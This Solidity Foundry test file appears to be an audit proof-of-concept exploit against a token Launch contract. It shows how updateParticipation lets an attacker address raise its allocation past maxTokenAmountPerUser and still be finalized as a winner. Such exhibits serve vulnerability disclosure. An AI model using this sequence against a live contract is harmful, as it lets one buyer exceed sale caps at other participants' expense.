// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_666_L11_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xA11CE);

    function exploit() internal override {
        uint256 unit = 10 ** launch.tokenDecimals();

        _attacker(ATTACKER);
        _protocol(address(launch));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupGroupWithLowPrice();
        _fundAttacker(10000 * unit);

        bytes32 initialId = bytes32("attacker-initial");
        bytes32 userId = bytes32("attacker-user");
        _participate(initialId, userId, 500 * unit, unit);

        bytes32 newId = bytes32("attacker-updated");
        _updateToExcessiveAmount(initialId, newId, userId, 5000 * unit, unit);

        _finalizeWinner(newId);

        ParticipationInfo memory info = launch.getParticipationInfo(newId);
        assertTrue(info.isFinalized, "attacker participation not finalized");
        assertGt(info.tokenAmount, 3000 * unit, "maxTokenAmountPerUser not bypassed");
        assertEq(launch.getTokensSoldByLaunchGroup(testLaunchGroupId), 5000 * unit, "wrong tokens sold");
    }

    function _setupGroupWithLowPrice() private {
        _setupLaunchGroup();
        vm.startPrank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true})
        );
        vm.stopPrank();
    }

    function _fundAttacker(uint256 amount) private {
        vm.prank(admin.addr);
        currency.transfer(ATTACKER, amount);
    }

    function _participate(bytes32 participationId, bytes32 userId, uint256 tokenAmount, uint256 unit)
        private
    {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: userId,
            userAddress: ATTACKER,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(ATTACKER);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateToExcessiveAmount(
        bytes32 prevId,
        bytes32 newId,
        bytes32 userId,
        uint256 newTokenAmount,
        uint256 unit
    ) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: ATTACKER,
            tokenAmount: newTokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(ATTACKER);
        launch.updateParticipation(req, sig);
    }

    function _finalizeWinner(bytes32 participationId) private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = participationId;

        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);
    }
}
